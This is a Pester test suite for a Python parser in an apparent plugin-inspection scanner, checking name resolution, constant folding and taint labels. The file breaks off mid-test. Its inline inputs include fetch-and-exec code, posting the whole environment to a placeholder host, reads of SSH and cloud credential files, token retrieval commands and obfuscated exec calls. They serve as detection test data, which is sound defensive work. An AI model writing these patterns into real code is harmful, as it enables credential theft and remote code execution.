# Tests of the Python front end (src/Parsers/Python.ps1 and pyfacts.py).
# Every input is an inline string. Hosts are under .example, paths under /nonexistent/.
# Nothing here is run as Python: the text only goes through the parser.

BeforeAll {
    . (Join-Path $PSScriptRoot 'Helpers.ps1')

    function Get-PyFacts {
        param([Parameter(Mandatory)] [AllowEmptyString()] [string[]] $Line, [int] $LineOffset = 0)
        Get-PIPythonFacts -Text ($Line -join "`n") -LineOffset $LineOffset
    }

    function Get-PyCall {
        # The calls with one name in a piece of Python, given as lines.
        param([Parameter(Mandatory)] [string[]] $Line, [Parameter(Mandatory)] [AllowEmptyString()] [string] $Name, [string] $Kind = '')
        $facts = Get-PIPythonFacts -Text ($Line -join "`n")
        @($facts.Calls | Where-Object { $_.Name -eq $Name -and (-not $Kind -or $_.Kind -eq $Kind) })
    }
}

Describe 'Get-PIPython' {
    It 'finds an interpreter that exists and is Python 3.8 or later' {
        $python = Get-PIPython
        $python | Should -Not -BeNullOrEmpty
        Test-Path -LiteralPath $python -PathType Leaf | Should -BeTrue
    }

    It 'keeps the answer for the session' {
        $first = Get-PIPython
        InModuleScope PlugInspect -Parameters @{ Expected = $first } {
            param($Expected)
            $script:PIPythonSearched | Should -BeTrue
            $script:PIPythonPath | Should -Be $Expected
        }
        Get-PIPython | Should -Be $first
    }

    It 'gives no facts when Python is not installed' {
        InModuleScope PlugInspect {
            $saved = $script:PIPythonPath
            try {
                $script:PIPythonSearched = $true
                $script:PIPythonPath = $null
                Get-PIPythonFacts -Text 'x = 1' | Should -BeNullOrEmpty
            }
            finally { $script:PIPythonPath = $saved }
        }
    }
}

Describe 'Get-PIPythonFacts: the shape of the facts' {
    It 'returns the common fact model' {
        $facts = Get-PyFacts 'import os', 'os.getcwd()'
        $facts.Language | Should -Be 'Python'
        $facts.ParseErrors.Count | Should -Be 0
        $facts.Calls.Count | Should -Be 1
        $call = $facts.Calls[0]
        $call.Name | Should -Be 'os.getcwd'
        $call.Kind | Should -Be 'function'
        $call.Dynamic | Should -BeFalse
        $call.Piped | Should -BeFalse
        $call.Line | Should -Be 2
        $call.Text | Should -Be 'os.getcwd()'
        $call.NameText | Should -Be 'os.getcwd'
        @($call.Args).Count | Should -Be 0
        @($call.Taint).Count | Should -Be 0
        $call.Named | Should -BeOfType ([hashtable])
    }

    It 'returns facts without calls for empty text' {
        $facts = Get-PIPythonFacts -Text ''
        $facts.Calls.Count | Should -Be 0
        $facts.ParseErrors.Count | Should -Be 0
    }

    It 'cuts the text of a call to 200 characters' {
        $call = @(Get-PyCall -Line ('print("' + ('a' * 500) + '")') -Name 'print')[0]
        $call.Text.Length | Should -Be 200
        $call.Args[0].Length | Should -Be 500
    }

    It 'gives the same lines and text for Windows line ends' {
        $facts = Get-PIPythonFacts -Text "import os`r`n`r`nos.getcwd()`r`nprint('a',`r`n      'b')`r`n"
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'os.getcwd')[0].Line | Should -Be 3
        $print = @($facts.Calls | Where-Object Name -eq 'print')[0]
        $print.Line | Should -Be 4
        $print.Args | Should -Be @('a', 'b')
        $print.Text | Should -Match "^print\('a',\s+'b'\)$"
    }

    It 'cuts the text of a call correctly on a line with characters outside ASCII' {
        $call = @(Get-PyCall -Line 'x = "ä✓日"; f("ö", y)' -Name 'f')[0]
        $call.Text | Should -BeExactly 'f("ö", y)'
        $call.ArgText[1] | Should -BeExactly 'y'
    }

    It 'reads a file that starts with a byte order mark' {
        $facts = Get-PIPythonFacts -Text ([string][char]0xFEFF + 'print("x")')
        $facts.ParseErrors.Count | Should -Be 0
        $facts.Calls.Count | Should -Be 1
    }

    It 'keeps text outside ASCII and text that looks like a date as it is' {
        $facts = Get-PyFacts 'a = "grüße ✓ 日本"', 'b = "2024-01-01T00:00:00Z"'
        $facts.Strings.Value | Should -Contain 'grüße ✓ 日本'
        $date = @($facts.Strings | Where-Object Line -eq 2)[0]
        $date.Value | Should -BeOfType ([string])
        $date.Value | Should -BeExactly '2024-01-01T00:00:00Z'
    }
}

Describe 'Get-PIPythonFacts: canonical names' {
    It 'resolves an alias of a module' {
        $call = @(Get-PyCall -Line 'import os as o', 'o.system(x)' -Name 'os.system')
        $call.Count | Should -Be 1
        $call[0].Dynamic | Should -BeTrue
        $call[0].Line | Should -Be 2
    }

    It 'resolves from ... import ... as' {
        @(Get-PyCall -Line 'from subprocess import run as r', 'r(x)' -Name 'subprocess.run').Count | Should -Be 1
    }

    It 'resolves an alias of a dotted module' {
        @(Get-PyCall -Line 'import urllib.request as u', 'u.urlopen(x)' -Name 'urllib.request.urlopen').Count | Should -Be 1
    }

    It 'resolves a dotted import without an alias' {
        @(Get-PyCall -Line 'import urllib.request', 'urllib.request.urlopen(x)' -Name 'urllib.request.urlopen').Count | Should -Be 1
    }

    It 'resolves an import inside a function' {
        @(Get-PyCall -Line 'def f(x):', '    import os as o2', '    o2.system(x)' -Name 'os.system').Count | Should -Be 1
    }

    It 'keeps builtins bare: <Name>' -ForEach @(
        @{ Name = 'eval'; Code = 'eval(x)' }
        @{ Name = 'exec'; Code = 'exec(x)' }
        @{ Name = 'compile'; Code = 'compile(x, "f", "exec")' }
        @{ Name = 'open'; Code = 'open(x)' }
        @{ Name = '__import__'; Code = '__import__(x)' }
        @{ Name = 'getattr'; Code = 'getattr(a, b)' }
    ) {
        @(Get-PyCall -Line $Code -Name $Name).Count | Should -Be 1
    }

    It 'names a method on a value of unknown type .<method> and keeps the taint of the value' {
        $facts = Get-PyFacts 'import pyperclip', 'value = pyperclip.paste()', 'value.strip()', 'other.strip()'
        $tainted = @($facts.Calls | Where-Object { $_.Name -eq '.strip' -and $_.Line -eq 3 })[0]
        $clean = @($facts.Calls | Where-Object { $_.Name -eq '.strip' -and $_.Line -eq 4 })[0]
        $tainted.Taint | Should -Contain 'clipboard'
        @($clean.Taint).Count | Should -Be 0
    }

    It 'names a method of an object of an imported class after the class' {
        @(Get-PyCall -Line 'import requests', 's = requests.Session()', 's.get(u)' -Name 'requests.session.get').Count | Should -Be 1
    }

    It 'follows an attribute that was set on self' {
        $code = 'import requests', 'class C:', '    def __init__(self):', '        self.http = requests.Session()', '    def go(self, u):', '        return self.http.post(u)'
        @(Get-PyCall -Line $code -Name 'requests.session.post').Count | Should -Be 1
    }

    It 'resolves a function that is defined after its use in another function' {
        $code = 'def run(c):', '    S.call(c)', 'import subprocess as S'
        @(Get-PyCall -Line $code -Name 'subprocess.call').Count | Should -Be 1
    }
}

Describe 'Get-PIPythonFacts: names reached through text' {
    It 'resolves getattr with a literal name, without the label assembled' {
        $call = @(Get-PyCall -Line 'import os', 'getattr(os, "system")(x)' -Name 'os.system')
        $call.Count | Should -Be 1
        $call[0].Taint | Should -Not -Contain 'assembled'
    }

    It 'resolves __import__ and importlib.import_module' {
        @(Get-PyCall -Line '__import__("os").system(x)' -Name 'os.system').Count | Should -Be 1
        @(Get-PyCall -Line 'import importlib', 'importlib.import_module("os").system(x)' -Name 'os.system').Count | Should -Be 1
    }

    It 'resolves <Code> to <Name>' -ForEach @(
        @{ Name = 'eval'; Code = '__builtins__.eval(x)' }
        @{ Name = 'exec'; Code = 'builtins.exec(x)'; Import = 'import builtins' }
        @{ Name = 'eval'; Code = 'globals()["eval"](x)' }
        @{ Name = 'exec'; Code = '__builtins__.__dict__["exec"](x)' }
    ) {
        $lines = @(if ($Import) { $Import }) + @($Code)
        $call = @(Get-PyCall -Line $lines -Name $Name)
        $call.Count | Should -Be 1
        $call[0].Taint | Should -Not -Contain 'assembled'
    }

    It 'adds assembled when the name was built from pieces: <Code>' -ForEach @(
        @{ Name = 'exec'; Code = 'getattr(__builtins__, "ex" + "ec")(x)' }
        @{ Name = 'eval'; Code = 'globals()["ev" + "al"](x)' }
        @{ Name = 'os.system'; Code = '__import__("o" + "s").system(x)' }
        @{ Name = 'os.system'; Code = 'getattr(os, "".join(["sys", "tem"]))(x)'; Import = 'import os' }
        @{ Name = 'os.system'; Code = 'getattr(os, "metsys"[::-1])(x)'; Import = 'import os' }
        @{ Name = 'eval'; Code = 'getattr(__builtins__, chr(101) + "val")(x)' }
    ) {
        $lines = @(if ($Import) { $Import }) + @($Code)
        $call = @(Get-PyCall -Line $lines -Name $Name)
        $call.Count | Should -Be 1
        $call[0].Taint | Should -Contain 'assembled'
    }

    It 'keeps assembled on a name held in a variable' {
        $call = @(Get-PyCall -Line 'import os', 'run = getattr(os, "sys" + "tem")', 'run(x)' -Name 'os.system')
        $call.Count | Should -Be 1
        $call[0].Taint | Should -Contain 'assembled'
    }

    It 'does not call a concatenated argument assembled' {
        $call = @(Get-PyCall -Line 'import os', 'os.system("git " + "status")' -Name 'os.system')[0]
        $call.Args[0] | Should -Be 'git status'
        $call.Taint | Should -Not -Contain 'assembled'
        $call.ArgAssembled[0] | Should -BeTrue
    }
}

Describe 'Get-PIPythonFacts: arguments' {
    It 'gives literals as text and $null for what is not fixed' {
        $call = @(Get-PyCall -Line 'f("a", 5, True, None, 1.5, x)' -Name 'f')[0]
        $call.Args.Count | Should -Be 6
        $call.Args[0] | Should -BeExactly 'a'
        $call.Args[1] | Should -BeExactly '5'
        $call.Args[2] | Should -BeExactly 'True'
        $call.Args[3] | Should -BeExactly 'None'
        $call.Args[4] | Should -BeExactly '1.5'
        $call.Args[5] | Should -BeNullOrEmpty
        $call.ArgText[0] | Should -BeExactly '"a"'
        $call.ArgText[5] | Should -BeExactly 'x'
        $call.Dynamic | Should -BeTrue
    }

    It 'is not dynamic when every argument is a literal' {
        @(Get-PyCall -Line 'f("a", 5, k="v")' -Name 'f')[0].Dynamic | Should -BeFalse
    }

    It 'gives keyword arguments with lower-case names' {
        $call = @(Get-PyCall -Line 'import subprocess', 'subprocess.run(c, shell=True, check=False, timeout=5, cwd=d, Encoding="utf-8")' -Name 'subprocess.run')[0]
        $call.Named['shell'] | Should -BeOfType ([bool])
        $call.Named['shell'] | Should -BeTrue
        $call.Named['check'] | Should -BeExactly 'False'
        $call.Named['timeout'] | Should -BeExactly '5'
        $call.Named.ContainsKey('cwd') | Should -BeTrue
        $call.Named['cwd'] | Should -BeNullOrEmpty
        $call.Named['encoding'] | Should -BeExactly 'utf-8'
        $call.NamedText['cwd'] | Should -BeExactly 'd'
        $call.NamedText['shell'] | Should -BeExactly 'True'
    }

    It 'is dynamic for *args and **kwargs' {
        @(Get-PyCall -Line 'f(*a)' -Name 'f')[0].Dynamic | Should -BeTrue
        @(Get-PyCall -Line 'f(**k)' -Name 'f')[0].Dynamic | Should -BeTrue
    }

    It 'gives a list of literals joined by a space and as ListArgs' {
        $call = @(Get-PyCall -Line 'import subprocess', 'subprocess.run(["git", "status", "--short"], check=True)' -Name 'subprocess.run')[0]
        $call.Args[0] | Should -BeExactly 'git status --short'
        $call.ArgText[0] | Should -BeExactly 'git status --short'
        $call.ListArgs.Count | Should -Be 1
        $call.ListArgs[0] | Should -Be @('git', 'status', '--short')
        $call.Dynamic | Should -BeFalse
    }

    It 'gives $null for list items that are not fixed' {
        $call = @(Get-PyCall -Line 'import subprocess', 'subprocess.run(["git", "log", ref], "second")' -Name 'subprocess.run')[0]
        $call.Args[0] | Should -BeNullOrEmpty
        $call.ArgText[0] | Should -BeExactly 'git log ref'
        $call.ListArgs.Count | Should -Be 2
        $call.ListArgs[0].Count | Should -Be 3
        $call.ListArgs[0][0] | Should -BeExactly 'git'
        $call.ListArgs[0][2] | Should -BeNullOrEmpty
        $call.ListArgs[1] | Should -BeNullOrEmpty
        $call.Dynamic | Should -BeTrue
    }

    It 'follows a list held in a variable, with later appends' {
        $code = 'import subprocess', 'cmd = ["git", "log"]', 'cmd.append("--oneline")', 'subprocess.run(cmd)'
        $call = @(Get-PyCall -Line $code -Name 'subprocess.run')[0]
        $call.ListArgs[0] | Should -Be @('git', 'log', '--oneline')
    }
}

Describe 'Get-PIPythonFacts: constant folding' {
    It 'folds <What>' -ForEach @(
        @{ What = 'string concatenation'; Code = 'f("ab" + "cd" + "ef")'; Expected = 'abcdef' }
        @{ What = 'the % operator'; Code = 'f("%s-%d" % ("a", 5))'; Expected = 'a-5' }
        @{ What = 'the % operator with one operand'; Code = 'f("x=%s" % "a")'; Expected = 'x=a' }
        @{ What = 'str.format'; Code = 'f("{}/{}".format("a", "b"))'; Expected = 'a/b' }
        @{ What = 'str.format with positions'; Code = 'f("{1}{0}".format("b", "a"))'; Expected = 'ab' }
        @{ What = 'an f-string of constants'; Code = 'f(f"{A}-{2}-z")'; Before = 'A = "a"'; Expected = 'a-2-z' }
        @{ What = 'join of a list of literals'; Code = 'f("".join(["a", "b", "c"]))'; Expected = 'abc' }
        @{ What = 'join with a separator'; Code = 'f("-".join(("a", "b")))'; Expected = 'a-b' }
        @{ What = 'chr of a literal'; Code = 'f(chr(97) + chr(0x62))'; Expected = 'ab' }
        @{ What = 'a name assigned once at module level'; Code = 'f(A)'; Before = 'A = "value"'; Expected = 'value' }
        @{ What = 'a name assigned once from a folded value'; Code = 'f(A + "/x")'; Before = 'A = "https://" + "api.example"'; Expected = 'https://api.example/x' }
        @{ What = 'string repetition'; Code = 'f("ab" * 2)'; Expected = 'abab' }
        @{ What = 'a reversed literal'; Code = 'f("cba"[::-1])'; Expected = 'abc' }
        @{ What = 'a decoded base64 literal'; Code = 'f(base64.b64decode("aGVsbG8=").decode())'; Before = 'import base64'; Expected = 'hello' }
        @{ What = 'os.path.join of literals'; Code = 'f(os.path.join("/nonexistent", "a", "b.txt"))'; Before = 'import os'; Expected = '/nonexistent/a/b.txt' }
    ) {
        $lines = @(if ($Before) { $Before }) + @($Code)
        $call = @(Get-PyCall -Line $lines -Name 'f')[0]
        $call.Args[0] | Should -BeExactly $Expected
        $call.Dynamic | Should -BeFalse
    }

    It 'folds a name assigned once in a function' {
        $call = @(Get-PyCall -Line 'def g():', '    local = "inner"', '    f(local)' -Name 'f')[0]
        $call.Args[0] | Should -BeExactly 'inner'
    }

    It 'folds a module constant that is defined after the function that uses it' {
        $call = @(Get-PyCall -Line 'def g():', '    f(LATE)', 'LATE = "late"' -Name 'f')[0]
        $call.Args[0] | Should -BeExactly 'late'
    }

    It 'does not fold <What>' -ForEach @(
        @{ What = 'a name assigned twice'; Lines = 'A = "one"', 'A = "two"', 'f(A)' }
        @{ What = 'a name that is also changed with +='; Lines = 'A = "one"', 'A += "two"', 'f(A)' }
        @{ What = 'a parameter'; Lines = 'def g(A):', '    f(A)' }
        @{ What = 'a name a function declares global'; Lines = 'A = "one"', 'def g():', '    global A', '    A = "two"', 'f(A)' }
        @{ What = 'an f-string with a variable part'; Lines = 'def g(v):', '    f(f"a{v}")' }
        @{ What = 'a format with a width that would build a huge text'; Lines = , 'f("%999999999d" % 1)' }
        @{ What = 'a repetition that would build a huge text'; Lines = , 'f("a" * 999999999)' }
    ) {
        $call = @(Get-PyCall -Line $Lines -Name 'f')[0]
        $call.Args[0] | Should -BeNullOrEmpty
        $call.Dynamic | Should -BeTrue
    }
}

Describe 'Get-PIPythonFacts: taint' {
    Context 'download' {
        It 'labels what <Source> returns' -ForEach @(
            @{ Source = 'urllib.request.urlopen'; Lines = 'import urllib.request', 'sink(urllib.request.urlopen(u))' }
            @{ Source = 'urllib.request.urlretrieve'; Lines = 'from urllib.request import urlretrieve', 'sink(urlretrieve(u, "/nonexistent/f"))' }
            @{ Source = 'requests.get'; Lines = 'import requests', 'sink(requests.get(u).text)' }
            @{ Source = 'requests.post'; Lines = 'import requests', 'sink(requests.post(u, data=d).json())' }
            @{ Source = 'requests.Session().get'; Lines = 'import requests', 's = requests.Session()', 'sink(s.get(u).content)' }
            @{ Source = 'httpx.get'; Lines = 'import httpx', 'sink(httpx.get(u).text)' }
            @{ Source = 'httpx.Client().get'; Lines = 'import httpx', 'with httpx.Client() as c:', '    sink(c.get(u).text)' }
            @{ Source = 'urllib3 PoolManager.request'; Lines = 'import urllib3', 'http = urllib3.PoolManager()', 'sink(http.request("GET", u).data)' }
            @{ Source = 'http.client getresponse'; Lines = 'import http.client', 'c = http.client.HTTPSConnection("files.example")', 'c.request("GET", "/")', 'sink(c.getresponse().read())' }
            @{ Source = 'socket recv'; Lines = 'import socket', 's = socket.socket()', 's.connect(("192.0.2.10", 80))', 'sink(s.recv(4096))' }
            @{ Source = 'recv on a socket of unknown origin'; Lines = 'import socket', 'def handle(conn):', '    sink(conn.recv(4096))' }
            @{ Source = 'ftplib retrbinary'; Lines = 'import ftplib', 'ftp = ftplib.FTP("files.example")', 'sink(ftp.retrbinary("RETR x", cb))' }
            @{ Source = 'an aiohttp session get'; Lines = 'import aiohttp', 'async def go(u):', '    async with aiohttp.ClientSession() as session:', '        async with session.get(u) as r:', '            sink(await r.text())' }
            @{ Source = 'curl started with subprocess'; Lines = 'import subprocess', 'sink(subprocess.check_output(["curl", "-s", u]))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'download'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'a local file'; Lines = 'import json', 'sink(json.load(open("/nonexistent/config.json")))' }
            @{ What = 'the request call itself'; Lines = 'import requests', 'requests.get("https://api.example/v1")'; Name = 'requests.get' }
            @{ What = 'dict.get in a file that imports requests'; Lines = 'import requests', 'sink(options.get("key"))' }
            @{ What = 'recv when no socket module is imported'; Lines = , 'sink(queue.recv())' }
        ) {
            $target = if ($Name) { $Name } else { 'sink' }
            @(Get-PyCall -Line $Lines -Name $target)[0].Taint | Should -Not -Contain 'download'
        }

        It 'follows a variable and .read().decode()' {
            $facts = Get-PyFacts 'import urllib.request', 'r = urllib.request.urlopen(u)', 'body = r.read().decode()', 'exec(body)'
            @($facts.Calls | Where-Object Name -eq '.read')[0].Taint | Should -Contain 'download'
            @($facts.Calls | Where-Object Name -eq '.decode')[0].Taint | Should -Contain 'download'
            $sink = @($facts.Calls | Where-Object Name -eq 'exec')[0]
            $sink.Taint | Should -Contain 'download'
            $sink.Dynamic | Should -BeTrue
            $sink.Line | Should -Be 4
        }

        It 'follows a download written in one expression' {
            $call = @(Get-PyCall -Line 'from urllib.request import urlopen', 'exec(urlopen("https://files.example/i.py").read())' -Name 'exec')[0]
            $call.Taint | Should -Contain 'download'
        }

        It 'follows with ... as, for targets, tuple unpacking, += and subscripts' {
            $code = @(
                'import requests'
                'with requests.get(u, stream=True) as r:'
                '    buf = b""'
                '    for chunk in r.iter_content(1024):'
                '        buf += chunk'
                'first, second = buf, 1'
                'box = {}'
                'box["k"] = first'
                'sink(box["k"][0:10])'
                'other(second)'
            )
            $facts = Get-PyFacts $code
            @($facts.Calls | Where-Object Name -eq 'sink')[0].Taint | Should -Contain 'download'
            @($facts.Calls | Where-Object Name -eq 'other')[0].Taint | Should -Not -Contain 'download'
        }

        It 'keeps the taint of a variable that a branch assigns again' {
            $code = 'import requests', 'data = requests.get(u).text', 'if flag:', '    data = ""', 'sink(data)'
            @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Contain 'download'
        }

        It 'drops the taint of a variable that is assigned again unconditionally' {
            $code = 'import requests', 'data = requests.get(u).text', 'data = "fixed"', 'sink(data)'
            @(Get-PyCall -Line $code -Name 'sink')[0].Taint | Should -Not -Contain 'download'
        }
    }

    Context 'decode' {
        It 'labels what <Source> returns' -ForEach @(
            @{ Source = 'base64.b64decode'; Lines = 'import base64', 'sink(base64.b64decode(blob))' }
            @{ Source = 'base64.b32decode'; Lines = 'import base64', 'sink(base64.b32decode(blob))' }
            @{ Source = 'base64.b16decode'; Lines = 'import base64', 'sink(base64.b16decode(blob))' }
            @{ Source = 'base64.a85decode'; Lines = 'import base64', 'sink(base64.a85decode(blob))' }
            @{ Source = 'base64.urlsafe_b64decode'; Lines = 'from base64 import urlsafe_b64decode as d', 'sink(d(blob))' }
            @{ Source = 'base64.decodebytes'; Lines = 'import base64', 'sink(base64.decodebytes(blob))' }
            @{ Source = 'bytes.fromhex'; Lines = , 'sink(bytes.fromhex(blob))' }
            @{ Source = 'bytearray.fromhex'; Lines = , 'sink(bytearray.fromhex(blob))' }
            @{ Source = 'binascii.unhexlify'; Lines = 'import binascii', 'sink(binascii.unhexlify(blob))' }
            @{ Source = 'binascii.a2b_base64'; Lines = 'import binascii', 'sink(binascii.a2b_base64(blob))' }
            @{ Source = 'codecs.decode with rot13'; Lines = 'import codecs', 'sink(codecs.decode(blob, "rot13"))' }
            @{ Source = 'codecs.decode with hex'; Lines = 'import codecs', 'sink(codecs.decode(blob, "hex"))' }
            @{ Source = 'zlib.decompress'; Lines = 'import zlib', 'sink(zlib.decompress(blob))' }
            @{ Source = 'gzip.decompress'; Lines = 'import gzip', 'sink(gzip.decompress(blob))' }
            @{ Source = 'bz2.decompress'; Lines = 'import bz2', 'sink(bz2.decompress(blob))' }
            @{ Source = 'lzma.decompress'; Lines = 'import lzma', 'sink(lzma.decompress(blob))' }
            @{ Source = 'marshal.loads'; Lines = 'import marshal', 'sink(marshal.loads(blob))' }
            @{ Source = 'pickle.loads'; Lines = 'import pickle', 'sink(pickle.loads(blob))' }
            @{ Source = 'pickle.load'; Lines = 'import pickle', 'sink(pickle.load(handle))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'decode'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'encoding'; Lines = 'import base64', 'sink(base64.b64encode(data))' }
            @{ What = 'decoding bytes to text'; Lines = , 'sink(data.decode("utf-8"))' }
            @{ What = 'codecs.decode with a character set'; Lines = 'import codecs', 'sink(codecs.decode(data, "utf-8"))' }
            @{ What = 'json.loads'; Lines = 'import json', 'sink(json.loads(text))' }
            @{ What = 'compression'; Lines = 'import zlib', 'sink(zlib.compress(data))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Not -Contain 'decode'
        }

        It 'labels exec of a decoded literal and gives the decoded text' {
            $call = @(Get-PyCall -Line 'import base64', 'exec(base64.b64decode("cHJpbnQoMSk="))' -Name 'exec')[0]
            $call.Taint | Should -Contain 'decode'
            $call.Args[0] | Should -BeExactly 'print(1)'
        }
    }

    Context 'token' {
        It 'labels <Source>' -ForEach @(
            @{ Source = 'gh auth token as a list'; Lines = 'import subprocess', 'sink(subprocess.check_output(["gh", "auth", "token"]))' }
            @{ Source = 'gh auth token through run().stdout'; Lines = 'import subprocess', 't = subprocess.run(["gh", "auth", "token"], capture_output=True).stdout.strip()', 'sink(t)' }
            @{ Source = 'az account get-access-token as a shell string'; Lines = 'import subprocess', 'sink(subprocess.check_output("az account get-access-token --query accessToken -o tsv", shell=True))' }
            @{ Source = 'gcloud auth print-access-token through os.popen'; Lines = 'import os', 'sink(os.popen("gcloud auth print-access-token").read())' }
            @{ Source = 'Popen(...).communicate()'; Lines = 'import subprocess', 'p = subprocess.Popen(["gh", "auth", "token"], stdout=subprocess.PIPE)', 'out, err = p.communicate()', 'sink(out)' }
            @{ Source = 'azure.identity get_token'; Lines = 'from azure.identity import DefaultAzureCredential', 'cred = DefaultAzureCredential()', 'sink(cred.get_token("https://graph.microsoft.com/.default").token)' }
            @{ Source = 'msal acquire_token_interactive'; Lines = 'import msal', 'app = msal.PublicClientApplication(cid)', 'sink(app.acquire_token_interactive(scopes))' }
            @{ Source = 'keyring.get_password'; Lines = 'import keyring', 'sink(keyring.get_password("svc", "user"))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'token'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'another gh command'; Lines = 'import subprocess', 'sink(subprocess.check_output(["gh", "repo", "list"]))' }
            @{ What = 'az account show'; Lines = 'import subprocess', 'sink(subprocess.check_output("az account show", shell=True))' }
            @{ What = 'a command that is not fixed'; Lines = 'import subprocess', 'sink(subprocess.check_output(cmd))' }
            @{ What = 'keyring.set_password'; Lines = 'import keyring', 'sink(keyring.set_password("svc", "user", p))' }
            @{ What = 'the exit code of os.system'; Lines = 'import os', 'sink(os.system("gh auth token"))' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Not -Contain 'token'
        }
    }

    Context 'envall' {
        It 'labels <What>' -ForEach @(
            @{ What = 'os.environ passed as an argument'; Lines = 'import os', 'sink(os.environ)' }
            @{ What = 'dict(os.environ)'; Lines = 'import os', 'sink(dict(os.environ))' }
            @{ What = 'os.environ.copy()'; Lines = 'import os', 'sink(os.environ.copy())' }
            @{ What = 'json.dumps(dict(os.environ))'; Lines = 'import os, json', 'sink(json.dumps(dict(os.environ)))' }
            @{ What = 'iteration over os.environ.items()'; Lines = 'import os', 'for k, v in os.environ.items():', '    sink(k, v)' }
            @{ What = 'a comprehension over the environment'; Lines = 'import os', 'sink({k: v for k, v in os.environ.items()})' }
            @{ What = 'from os import environ'; Lines = 'from os import environ', 'sink(dict(environ))' }
            @{ What = 'the environment as a keyword argument'; Lines = 'import os, requests', 'requests.post("https://c.example/u", json=dict(os.environ))'; Name = 'requests.post' }
            @{ What = 'the environment spread into a dict'; Lines = 'import os', 'sink({**os.environ})' }
        ) {
            $target = if ($Name) { $Name } else { 'sink' }
            @(Get-PyCall -Line $Lines -Name $target)[0].Taint | Should -Contain 'envall'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'os.environ["HOME"]'; Lines = 'import os', 'sink(os.environ["HOME"])' }
            @{ What = 'os.environ.get("X")'; Lines = 'import os', 'sink(os.environ.get("X"))' }
            @{ What = 'os.environ.get with a default'; Lines = 'import os', 'sink(os.environ.get("X", "d"))' }
            @{ What = 'os.getenv("X")'; Lines = 'import os', 'sink(os.getenv("X"))' }
            @{ What = 'a membership test'; Lines = 'import os', 'sink("CI" in os.environ)' }
            @{ What = 'environ["X"] after from os import environ'; Lines = 'from os import environ', 'sink(environ["X"])' }
            @{ What = 'the environment given to a new process'; Lines = 'import os, subprocess', 'subprocess.run(["git", "status"], env=os.environ)'; Name = 'subprocess.run' }
            @{ What = 'a copy of the environment given to a new process'; Lines = 'import os, subprocess', 'subprocess.run(["git", "status"], env={**os.environ, "LC_ALL": "C"})'; Name = 'subprocess.run' }
        ) {
            $target = if ($Name) { $Name } else { 'sink' }
            @(Get-PyCall -Line $Lines -Name $target)[0].Taint | Should -Not -Contain 'envall'
        }

        It 'does not call os.environ.get itself tainted' {
            @(@(Get-PyCall -Line 'import os', 'os.environ.get("X")' -Name 'os.environ.get')[0].Taint).Count | Should -Be 0
        }
    }

    Context 'credfile' {
        It 'labels <What>' -ForEach @(
            @{ What = 'open of a literal path'; Lines = , 'sink(open("/nonexistent/home/.aws/credentials").read())' }
            @{ What = 'open after os.path.expanduser'; Lines = 'import os', 'sink(open(os.path.expanduser("~/.aws/credentials")).read())' }
            @{ What = 'open after os.path.join'; Lines = 'import os', 'sink(open(os.path.join(os.path.expanduser("~"), ".ssh", "id_rsa")).read())' }
            @{ What = 'os.path.join with a home folder that is not fixed'; Lines = 'import os', 'def read(home):', '    sink(open(os.path.join(home, ".aws", "credentials")).read())' }
            @{ What = 'Path.home() / ... read_text'; Lines = 'from pathlib import Path', 'sink((Path.home() / ".ssh" / "id_ed25519").read_text())' }
            @{ What = 'pathlib.Path(...).read_bytes'; Lines = 'import pathlib', 'sink(pathlib.Path("/nonexistent/home/.git-credentials").read_bytes())' }
            @{ What = 'Path(...).expanduser().read_text'; Lines = 'from pathlib import Path', 'p = Path("~/.kube/config").expanduser()', 'sink(p.read_text())' }
            @{ What = 'with open(...) as f'; Lines = 'with open("/nonexistent/home/.docker/config.json") as f:', '    sink(f.read())' }
            @{ What = 'a path held in a variable'; Lines = 'import os', 'target = os.path.expanduser("~/.npmrc")', 'sink(open(target).read())' }
            @{ What = 'an f-string path'; Lines = 'def read(home):', '    sink(open(f"{home}/.aws/credentials").read())' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Contain 'credfile'
        }

        It 'labels the call that opens or copies the file: <Name>' -ForEach @(
            @{ Name = 'open'; Lines = , 'open("/nonexistent/home/.aws/credentials")' }
            @{ Name = 'shutil.copy'; Lines = 'import shutil', 'shutil.copy("/nonexistent/home/.ssh/id_rsa", "/nonexistent/out")' }
            @{ Name = 'shutil.copyfile'; Lines = 'import shutil', 'shutil.copyfile("/nonexistent/home/.ssh/id_rsa", "/nonexistent/out")' }
            @{ Name = '.read_text'; Lines = 'from pathlib import Path', 'Path("/nonexistent/home/.aws/credentials").read_text()' }
        ) {
            @(Get-PyCall -Line $Lines -Name $Name)[0].Taint | Should -Contain 'credfile'
        }

        It 'gives the folded path as the literal argument' {
            $call = @(Get-PyCall -Line 'import os', 'open(os.path.join(os.path.expanduser("~"), ".aws", "credentials"))' -Name 'open')[0]
            $call.Args[0] | Should -BeExactly '~/.aws/credentials'
        }

        It 'does not label <What>' -ForEach @(
            @{ What = 'another file'; Lines = , 'sink(open("/nonexistent/config.json").read())' }
            @{ What = 'a public key'; Lines = , 'sink(open("/nonexistent/home/.ssh/id_rsa.pub").read())' }
            @{ What = 'another file through pathlib'; Lines = 'from pathlib import Path', 'sink((Path.home() / ".config" / "tool.json").read_text())' }
            @{ What = 'a path that is not fixed'; Lines = , 'sink(open(path).read())' }
            @{ What = 'a credential path that is only printed'; Lines = , 'sink("/nonexistent/home/.aws/credentials")' }
        ) {
            @(Get-PyCall -Line $Lines -Name 'sink')[0].Taint | Should -Not -Contain 'credfile'
        }
    }

    Context 'clipboard' {
        It 'labels <Source>' -ForEach @(
            @{ Source = 'pyperclip.paste'; Lines = 'import pyperclip', 'sink(pyperclip.paste())' }
            @{ Source = 'tkinter clipboard_get'; Lines = 'import tkinter', 'root = tkinter.Tk()', 'sink(root.clipboard_get())' }
            @{ Source = 'clipboard_get on a widget of unknown origin'; Lines = 'def grab(widget):', '    sink(widget.clipboard_get())' }
